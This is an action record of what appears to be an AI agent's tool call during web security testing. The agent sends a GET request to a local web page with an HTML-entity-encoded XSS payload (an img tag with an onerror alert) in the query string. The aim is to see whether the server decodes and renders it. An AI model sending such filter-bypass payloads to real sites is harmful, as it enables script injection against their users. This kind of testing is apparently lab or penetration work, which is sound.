# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证HTML实体编码payload是否被服务端二次解码后渲染为可执行HTML","directly_call_identifier":"test_html_entity_xss_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"XSS","method":"GET","query-params":"name=\u0026#60;img src=x onerror=alert('XSS')\u0026#62;","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32787/page"},"next_movements":[{"id":"test_non_tag_xss_vectors","op":"doing"}]}
```

